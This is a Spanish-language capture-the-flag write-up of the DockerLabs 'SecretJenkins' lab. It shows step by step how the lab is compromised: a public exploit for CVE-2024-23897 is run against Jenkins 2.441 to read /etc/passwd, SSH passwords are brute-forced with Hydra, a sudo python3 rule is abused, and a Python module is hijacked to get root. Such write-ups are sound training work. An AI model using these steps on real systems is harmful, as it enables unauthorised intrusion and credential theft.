# 🕵️ Writeup — *SecretJenkins* (DockerLabs)

## 1) Nmap
```bash
nmap -sS -sV -sc -p- 172.17.0.2
```
**Puertos:**  
- `22/tcp (SSH)`  
- `8080/tcp (HTTP)`  

---

## 2) Enumeración — Jenkins
Desde navegador en `http://172.17.0.2:8080/` aparece login de **Jenkins**.  

Se identifica versión con WhatWeb:
```bash
whatweb http://172.17.0.2:8080/
```
**Resultado:** `Jenkins 2.441` (vulnerable).

---

## 3) Explotación Jenkins
Se clona exploit público para CVE-2024-23897:
```bash
git clone https://github.com/Shinkirou789/Jenkins-2.441-exploit.git
cd Jenkins-2.441-exploit
chmod 0700 CVE-2024-23897.sh
```

Se ejecuta contra el servidor:
```bash
./CVE-2024-23897.sh http://172.17.0.2:8080/ /etc/passwd
```

**Resultado:** aparecen usuarios `pinguinito` y `bobby`.

---

## 4) Fuerza bruta con Hydra
Se genera lista de usuarios y se ejecuta Hydra:
```bash
hydra -L users.txt -P /usr/share/wordlists/rockyou.txt ssh://172.17.0.2 -f -t 4
```

**Resultado:**  
Usuario: **bobby**  
Password: **chocolate**

---

## 5) Acceso inicial
Se accede vía SSH:
```bash
ssh bobby@172.17.0.2
```

---

## 6) Privilegios — a pinguinito
```bash
sudo -l
```
**Resultado:**
```
User bobby may run the following commands on 8d00d2e46465:
    (pinguinito) NOPASSWD: /usr/bin/python3
```

Se ejecuta:
```bash
sudo -u pinguinito /usr/bin/python3 -c 'import os; os.system("/bin/bash")'
```

Se obtiene shell como `pinguinito`.

---

## 7) Privilegios — root
Nuevamente se revisan permisos:
```bash
sudo -l
```
**Resultado:**
```
User pinguinito may run the following commands on 8d00d2e46465:
    (ALL) NOPASSWD: /usr/bin/python3 /opt/script.py
```

Se revisa:
```bash
ls -l /opt/script.py
```
El archivo pertenece a root y no es editable.  
Se busca secuestro de módulo: el script usa **shutil**.

Se comprueba permisos en `/opt`:
```bash
ls -ld /opt
```
Es posible escribir ahí.

Se crea módulo malicioso:
```bash
echo 'import os; os.system("/bin/bash")' > /opt/shutil.py
```

Se ejecuta el binario permitido:
```bash
sudo /usr/bin/python3 /opt/script.py
```

Se obtiene shell como **root**.

---

## 8) Verificación
```bash
whoami
id
```
**Salida esperada:**
```
root
uid=0(root) gid=0(root) groups=0(root)
```
